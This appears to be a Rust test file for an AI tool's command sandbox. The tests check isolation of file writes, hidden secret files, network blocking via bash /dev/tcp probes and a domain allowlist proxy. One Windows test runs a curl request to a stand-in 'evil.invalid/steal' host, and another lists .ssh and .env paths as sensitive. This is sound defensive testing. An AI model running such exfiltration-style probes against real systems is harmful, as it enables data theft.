use super::*;

#[test]
fn confined_commands_write_only_the_copy_and_cannot_reach_out() {
    let base = std::env::temp_dir().join(format!("ziyuan-haoshe-{}", std::process::id()));
    let (work, outside, hidden) = (base.join("work"), base.join("outside"), base.join("hidden"));
    for dir in [&work, &outside, &hidden] {
        std::fs::create_dir_all(dir).unwrap();
    }
    std::fs::write(hidden.join("secret"), "机密").unwrap();
    let script = format!(
        "touch {w}/ok; touch {o}/escaped 2>/dev/null; cat {h}/secret 2>/dev/null; echo done",
        w = work.display(),
        o = outside.display(),
        h = hidden.display()
    );
    let confined = shell(
        &script,
        Mode::Auto,
        Network::Off,
        &work,
        &[],
        std::slice::from_ref(&hidden),
    );
    if available().is_err() {
        // 本机没有号舍（如 Windows、未装 bubblewrap）：auto 与 require 都拒绝，不照常运行。
        // CI 的 Linux 与 macOS 装有号舍，下面的隔离才真测。
        for result in [
            confined,
            shell("echo x", Mode::Require, Network::Off, &work, &[], &[]),
        ] {
            let error = result.err().expect("号舍不可用时须拒绝");
            let unavailable = error
                .downcast_ref::<SandboxUnavailable>()
                .expect("稳定的错误类型");
            assert_eq!(unavailable.platform, std::env::consts::OS);
            assert_eq!(unavailable.operation, "run_tests");
            assert!(error.to_string().contains("ZIYUAN_SANDBOX=off"), "{error}");
        }
        std::fs::remove_dir_all(base).unwrap();
        return;
    }
    let Confined {
        command: mut child,
        note,
        ..
    } = confined.unwrap();
    let out = child.output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("done"),
        "{note}: {stdout} {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(work.join("ok").exists(), "可写副本应能写");
    assert!(!outside.join("escaped").exists(), "副本以外不可写");
    assert!(!stdout.contains("机密"), "隐去的目录不可读");

    // 不可联网：连本机端口也连不上。
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    // bash 的 /dev/tcp：Linux 与 macOS 都有 bash，不依赖 nc。
    let probe = format!(
        "bash -c 'exec 3<>/dev/tcp/127.0.0.1/{port}' 2>/dev/null && echo REACHED; echo probed"
    );
    // 对照：不入号舍时连得上，可见探测本身有效。
    let mut child = shell(&probe, Mode::Off, Network::Off, &work, &[], &[])
        .unwrap()
        .command;
    let out = String::from_utf8_lossy(&child.output().unwrap().stdout).into_owned();
    assert!(out.contains("REACHED"), "{out}");
    let mut child = shell(&probe, Mode::Auto, Network::Off, &work, &[], &[])
        .unwrap()
        .command;
    let out = String::from_utf8_lossy(&child.output().unwrap().stdout).into_owned();
    assert!(out.contains("probed") && !out.contains("REACHED"), "{out}");
    std::fs::remove_dir_all(base).unwrap();
}

#[test]
fn off_runs_plainly_and_says_so() {
    let dir = std::env::temp_dir();
    let Confined {
        command: mut child,
        note,
        ..
    } = shell("echo plain", Mode::Off, Network::Off, &dir, &[], &[]).unwrap();
    assert!(note.contains("未入号舍"), "{note}");
    assert!(String::from_utf8_lossy(&child.output().unwrap().stdout).contains("plain"));
}

#[test]
fn allowed_domains_pass_through_the_door_and_nothing_else_does() {
    if available().is_err() || (cfg!(target_os = "linux") && find_in_path("socat").is_none()) {
        eprintln!("跳过：本机没有号舍或 socat");
        return;
    }
    // 号舍外的一个小网站，只答一句话。
    let site = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = site.local_addr().unwrap().port();
    std::thread::spawn(move || {
        use std::io::{Read, Write};
        for mut conn in site.incoming().flatten() {
            let mut buf = [0u8; 1024];
            let _ = conn.read(&mut buf);
            let _ = conn.write_all(b"HTTP/1.0 200 OK\r\n\r\nWELCOME");
        }
    });
    // 只用 bash 的 /dev/tcp 讲代理协议，不依赖 curl 对本机地址的代理例外。
    let script = format!(
        "p=${{HTTP_PROXY##*:}}; ask() {{ exec 3<>/dev/tcp/127.0.0.1/$p; \
         printf \"GET http://$1/ HTTP/1.0\\r\\n\\r\\n\" >&3; cat <&3; exec 3<&-; }}; \
         ask 127.0.0.1:{port}; echo; ask example.com; echo; \
         (exec 4<>/dev/tcp/127.0.0.1/{port}) 2>/dev/null && echo DIRECT; echo end"
    );
    let rules = Rules {
        network: Network::only(vec!["127.0.0.1".into()]).unwrap(),
        ..Rules::default()
    };
    let confined = confine("bash", &["-c".into(), script], &rules).unwrap();
    assert!(
        confined.note.contains("只放行 127.0.0.1"),
        "{}",
        confined.note
    );
    let mut child = confined.command;
    let out = child
        .env_clear()
        .env("PATH", std::env::var_os("PATH").unwrap())
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("WELCOME"),
        "名单上的地址经门吏可达：{stdout}"
    );
    assert!(
        stdout.contains("403") && stdout.contains("不放行 example.com"),
        "{stdout}"
    );
    assert!(
        stdout.contains("end") && !stdout.contains("DIRECT"),
        "绕过门吏直连不可达：{stdout}"
    );
    assert_eq!(confined.proxy.unwrap().denied(), ["example.com"]);
    assert!(Network::only(vec!["https://x.com".into()]).is_err());
}

#[test]
fn run_shell_off_captures_output_and_reports_verdict() {
    let base = std::env::temp_dir().join(format!("ziyuan-run-shell-{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();
    let env: Vec<(String, OsString)> = ["PATH", "SystemRoot", "COMSPEC"]
        .iter()
        .filter_map(|k| std::env::var_os(k).map(|v| ((*k).to_owned(), v)))
        .collect();
    let out = run_shell(&ShellRunSpec {
        command: "echo run-shell-ok",
        mode: Mode::Off,
        network: Network::Off,
        work_dir: &base,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &env,
        timeout: Duration::from_secs(10),
        max_output: 4096,
        max_failure_scan: 4096,
        cancel: None,
    })
    .unwrap();
    assert!(out.passed, "{out:?}");
    assert!(out.tail.contains("run-shell-ok"), "{out:?}");
    assert!(out.haoshe_note.contains("未入号舍"), "{out:?}");
    assert!(out.failure_scan.is_none());
    let _ = fs::remove_dir_all(&base);
}

#[cfg(windows)]
#[test]
fn run_shell_windows_appcontainer_isolates_copy_blocks_host_and_honors_policies() {
    let root = std::env::temp_dir().join(format!("ziyuan-win-w2-{}", std::process::id()));
    let base = root.join("sandbox");
    let work = base.join("project");
    let host = root.join("host-secret");
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&work).unwrap();
    fs::create_dir_all(&host).unwrap();
    let secret_file = host.join("secret.txt");
    fs::write(&secret_file, "HOST_TOP_SECRET_131").unwrap();

    // 1. Network::Open rejected explicitly under ADR-0001 zero-capability policy.
    let net_err = run_shell(&ShellRunSpec {
        command: "echo x",
        mode: Mode::Auto,
        network: Network::Open,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &[],
        timeout: Duration::from_secs(5),
        max_output: 1024,
        max_failure_scan: 1024,
        cancel: None,
    })
    .unwrap_err();
    let net_unavail = net_err
        .downcast_ref::<SandboxUnavailable>()
        .expect("must return SandboxUnavailable");
    assert!(
        net_unavail.reason.contains("零网络能力"),
        "{}",
        net_unavail.reason
    );

    // 2. External CARGO_TARGET_DIR / extra_writable rejected explicitly under ADR-0001 W2 policy.
    let extra = vec![root.join("external-target")];
    let dir_err = run_shell(&ShellRunSpec {
        command: "echo x",
        mode: Mode::Require,
        network: Network::Off,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &extra,
        readonly_toolchains: &[],
        hidden: &[],
        env: &[],
        timeout: Duration::from_secs(5),
        max_output: 1024,
        max_failure_scan: 1024,
        cancel: None,
    })
    .unwrap_err();
    let dir_unavail = dir_err
        .downcast_ref::<SandboxUnavailable>()
        .expect("must return SandboxUnavailable");
    assert!(
        dir_unavail.reason.contains("CARGO_TARGET_DIR"),
        "{}",
        dir_unavail.reason
    );

    // 3. Default Mode::Auto + Network::Off runs inside native Windows AppContainer + Job,
    //    filters reserved host env vars, allows copy writes, and blocks host secrets.
    let host_env: Vec<(String, OsString)> =
        ["PATH", "SystemRoot", "USERPROFILE", "TEMP", "APPDATA"]
            .iter()
            .filter_map(|k| std::env::var_os(k).map(|v| ((*k).to_owned(), v)))
            .collect();
    let cmd = format!(
        "echo INSIDE_OK>inside.txt && type \"{}\" & echo W2_DONE",
        secret_file.display()
    );
    let out = run_shell(&ShellRunSpec {
        command: &cmd,
        mode: Mode::Auto,
        network: Network::Off,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: std::slice::from_ref(&host),
        env: &host_env,
        timeout: Duration::from_secs(15),
        max_output: 4096,
        max_failure_scan: 4096,
        cancel: None,
    })
    .unwrap();
    assert!(out.passed, "{out:?}");
    assert_eq!(out.verdict, "通过（退出码 0）");
    assert!(
        out.haoshe_note
            .contains("号舍（Windows AppContainer＋Job）"),
        "{out:?}"
    );
    assert!(out.tail.contains("W2_DONE"), "{out:?}");
    assert!(
        !out.tail.contains("HOST_TOP_SECRET_131"),
        "host secret must stay blocked: {out:?}"
    );
    assert!(
        fs::read_to_string(work.join("inside.txt"))
            .unwrap()
            .contains("INSIDE_OK")
    );

    // 4. Cancellation flag terminates the AppContainer Job promptly.
    let cancel = AtomicBool::new(true);
    let cancelled = run_shell(&ShellRunSpec {
        command: "ping -n 6 127.0.0.1 > NUL",
        mode: Mode::Require,
        network: Network::Off,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &host_env,
        timeout: Duration::from_secs(10),
        max_output: 1024,
        max_failure_scan: 1024,
        cancel: Some(&cancel),
    })
    .unwrap();
    assert!(!cancelled.passed, "{cancelled:?}");
    assert!(cancelled.verdict.contains("已取消"), "{cancelled:?}");

    // 5. Bounded tail vs larger failure_scan window on failing command.
    let mut big = String::from("EARLY_PANIC_MARKER\n");
    big.push_str(&"0123456789abcdef\n".repeat(40));
    big.push_str("FINAL_LINE\n");
    fs::write(work.join("big.txt"), big).unwrap();
    let failed = run_shell(&ShellRunSpec {
        command: "type big.txt & exit /b 2",
        mode: Mode::Auto,
        network: Network::Off,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &host_env,
        timeout: Duration::from_secs(15),
        max_output: 64,
        max_failure_scan: 4096,
        cancel: None,
    })
    .unwrap();
    assert!(!failed.passed, "{failed:?}");
    assert_eq!(failed.verdict, "未通过（退出码 2）");
    assert!(failed.tail_truncated, "{failed:?}");
    assert!(failed.tail.contains("FINAL_LINE"), "{failed:?}");
    assert!(!failed.tail.contains("EARLY_PANIC_MARKER"), "{failed:?}");
    let scan = failed.failure_scan.as_deref().unwrap_or("");
    assert!(scan.contains("EARLY_PANIC_MARKER"), "{scan}");

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn run_shell_off_honors_cancellation_flag() {
    let base = std::env::temp_dir().join(format!("ziyuan-run-shell-cancel-{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();
    let cancel = AtomicBool::new(true);
    let cmd = if cfg!(windows) {
        "ping -n 6 127.0.0.1 > NUL"
    } else {
        "sleep 5"
    };
    let out = run_shell(&ShellRunSpec {
        command: cmd,
        mode: Mode::Off,
        network: Network::Off,
        work_dir: &base,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &[],
        timeout: Duration::from_secs(10),
        max_output: 1024,
        max_failure_scan: 1024,
        cancel: Some(&cancel),
    })
    .unwrap();
    assert!(!out.passed, "{out:?}");
    assert!(out.verdict.contains("已取消"), "{out:?}");
    let _ = fs::remove_dir_all(&base);
}

#[cfg(windows)]
#[test]
fn run_shell_windows_admits_readonly_toolchain_snapshot_and_rejects_sensitive_dirs() {
    let root = std::env::temp_dir().join(format!("ziyuan-win-tc-{}", std::process::id()));
    let base = root.join("sandbox");
    let work = base.join("project");
    let tc = root.join("portable-tc");
    let tc_bin = tc.join("bin");
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&work).unwrap();
    fs::create_dir_all(&tc_bin).unwrap();
    fs::write(
        tc_bin.join("mytool.cmd"),
        "@echo off\r\necho PORTABLE_TOOL_OK_135\r\n(echo TAMPER>>\"%~dp0ro.txt\") 2>NUL\r\ntype \"%~dp0ro.txt\"\r\n",
    )
    .unwrap();
    fs::write(tc_bin.join("ro.txt"), "ORIGINAL_RO").unwrap();

    let host_env: Vec<(String, OsString)> = ["PATH", "SystemRoot"]
        .iter()
        .filter_map(|k| std::env::var_os(k).map(|v| ((*k).to_owned(), v)))
        .collect();

    // 1. Without explicit admission, mytool is not found / inaccessible.
    let un_admitted = run_shell(&ShellRunSpec {
        command: "mytool",
        mode: Mode::Require,
        network: Network::Off,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &host_env,
        timeout: Duration::from_secs(15),
        max_output: 4096,
        max_failure_scan: 4096,
        cancel: None,
    })
    .unwrap();
    assert!(
        !un_admitted.passed,
        "unadmitted tool must fail: {un_admitted:?}"
    );

    // 2. With explicit admission, mytool runs cleanly from private read-only snapshot,
    //    cannot overwrite files in the snapshot, and leaves host dir untouched.
    let admitted = run_shell(&ShellRunSpec {
        command: "mytool",
        mode: Mode::Require,
        network: Network::Off,
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: std::slice::from_ref(&tc),
        hidden: &[],
        env: &host_env,
        timeout: Duration::from_secs(15),
        max_output: 4096,
        max_failure_scan: 4096,
        cancel: None,
    })
    .unwrap();
    assert!(admitted.passed, "{admitted:?}");
    assert!(
        admitted.tail.contains("PORTABLE_TOOL_OK_135"),
        "{admitted:?}"
    );
    assert!(admitted.tail.contains("ORIGINAL_RO"), "{admitted:?}");
    assert!(
        !admitted.tail.contains("TAMPER"),
        "read-only snapshot must reject write: {admitted:?}"
    );
    assert!(
        admitted.haoshe_note.contains("准入只读工具链 1 处"),
        "{admitted:?}"
    );
    assert_eq!(
        fs::read_to_string(tc_bin.join("ro.txt")).unwrap(),
        "ORIGINAL_RO"
    );

    // 3. Fail-closed rejections: relative path, missing path, sensitive roots, secret components.
    let mut bad_paths = vec![
        PathBuf::from("relative/tc"),
        root.join("does-not-exist"),
        PathBuf::from(r"C:\"),
    ];
    if let Some(up) = std::env::var_os("USERPROFILE") {
        bad_paths.push(PathBuf::from(up));
    }
    let ssh_dir = root.join(".ssh");
    fs::create_dir_all(&ssh_dir).unwrap();
    bad_paths.push(ssh_dir);

    let nested_env_tc = root.join("bad-tc-env");
    fs::create_dir_all(&nested_env_tc).unwrap();
    fs::write(nested_env_tc.join(".env.local"), "SECRET=1").unwrap();
    bad_paths.push(nested_env_tc);

    for bad in &bad_paths {
        let err = run_shell(&ShellRunSpec {
            command: "echo hi",
            mode: Mode::Require,
            network: Network::Off,
            work_dir: &work,
            sandbox_base: &base,
            extra_writable: &[],
            readonly_toolchains: std::slice::from_ref(bad),
            hidden: &[],
            env: &host_env,
            timeout: Duration::from_secs(5),
            max_output: 1024,
            max_failure_scan: 1024,
            cancel: None,
        })
        .unwrap_err();
        assert!(
            err.downcast_ref::<SandboxUnavailable>().is_some(),
            "expected SandboxUnavailable for {}: {err}",
            bad.display()
        );
    }

    let _ = fs::remove_dir_all(&root);
}

#[cfg(windows)]
#[test]
fn run_shell_windows_allowlist_door_forwards_allowed_blocks_disallowed_and_direct_tcp() {
    use std::io::Write;
    use std::net::TcpListener;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, AtomicUsize};

    let root = std::env::temp_dir().join(format!("ziyuan-win-allow-{}", std::process::id()));
    let base = root.join("sandbox");
    let work = base.join("project");
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&work).unwrap();

    let upstream = TcpListener::bind("127.0.0.1:0").unwrap();
    let upstream_port = upstream.local_addr().unwrap().port();
    upstream.set_nonblocking(true).unwrap();
    let stop = Arc::new(AtomicBool::new(false));
    let stop_up = Arc::clone(&stop);
    let upstream_hits = Arc::new(AtomicUsize::new(0));
    let up_hits_bg = Arc::clone(&upstream_hits);
    let upstream_thread = std::thread::spawn(move || {
        while !stop_up.load(Ordering::Relaxed) {
            match upstream.accept() {
                Ok((mut stream, _)) => {
                    up_hits_bg.fetch_add(1, Ordering::SeqCst);
                    let mut buf = [0u8; 1024];
                    let _ = stream.read(&mut buf);
                    let body = "DOOR_UPSTREAM_OK_138";
                    let _ = write!(
                        stream,
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                }
                Err(e) if e.kind() == io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => break,
            }
        }
    });

    let direct = TcpListener::bind("127.0.0.1:0").unwrap();
    let direct_port = direct.local_addr().unwrap().port();
    direct.set_nonblocking(true).unwrap();
    let direct_hits = Arc::new(AtomicUsize::new(0));
    let dh = Arc::clone(&direct_hits);
    let stop_dir = Arc::clone(&stop);
    let direct_thread = std::thread::spawn(move || {
        while !stop_dir.load(Ordering::Relaxed) {
            match direct.accept() {
                Ok(_) => {
                    dh.fetch_add(1, Ordering::SeqCst);
                }
                Err(e) if e.kind() == io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                Err(_) => break,
            }
        }
    });

    let system_root = std::env::var_os("SystemRoot").unwrap();
    let curl = PathBuf::from(system_root).join("System32").join("curl.exe");
    let curl_str = curl.to_string_lossy().into_owned();
    let host_env: Vec<(String, OsString)> = ["PATH", "SystemRoot"]
        .iter()
        .filter_map(|k| std::env::var_os(k).map(|v| ((*k).to_owned(), v)))
        .collect();

    let cmd = format!(
        r#""{curl_str}" -sS --max-time 5 http://127.0.0.1:{upstream_port}/ok && echo. && "{curl_str}" -sS -w " [DENY_CODE:%{{http_code}}]" --max-time 5 http://evil.invalid/steal && echo. && ("{curl_str}" --noproxy "*" -sS --max-time 2 http://127.0.0.1:{direct_port}/direct && echo DIRECT_ESCAPED || echo DIRECT_BLOCKED)"#
    );

    let out = run_shell(&ShellRunSpec {
        command: &cmd,
        mode: Mode::Require,
        network: Network::only(vec!["127.0.0.1".into()]).unwrap(),
        work_dir: &work,
        sandbox_base: &base,
        extra_writable: &[],
        readonly_toolchains: &[],
        hidden: &[],
        env: &host_env,
        timeout: Duration::from_secs(20),
        max_output: 4096,
        max_failure_scan: 4096,
        cancel: None,
    })
    .unwrap();

    stop.store(true, Ordering::SeqCst);
    upstream_thread.join().unwrap();
    direct_thread.join().unwrap();

    assert!(out.passed, "{out:?}");
    assert!(out.tail.contains("DOOR_UPSTREAM_OK_138"), "{out:?}");
    assert!(out.tail.contains("[DENY_CODE:403]"), "{out:?}");
    assert!(out.tail.contains("DIRECT_BLOCKED"), "{out:?}");
    assert!(!out.tail.contains("DIRECT_ESCAPED"), "{out:?}");
    assert!(out.haoshe_note.contains("只放行 127.0.0.1"), "{out:?}");
    assert!(
        out.haoshe_note.contains("门吏已拦下：evil.invalid"),
        "{out:?}"
    );
    assert!(upstream_hits.load(Ordering::SeqCst) >= 1);
    assert_eq!(direct_hits.load(Ordering::SeqCst), 0);

    let _ = fs::remove_dir_all(&root);
}
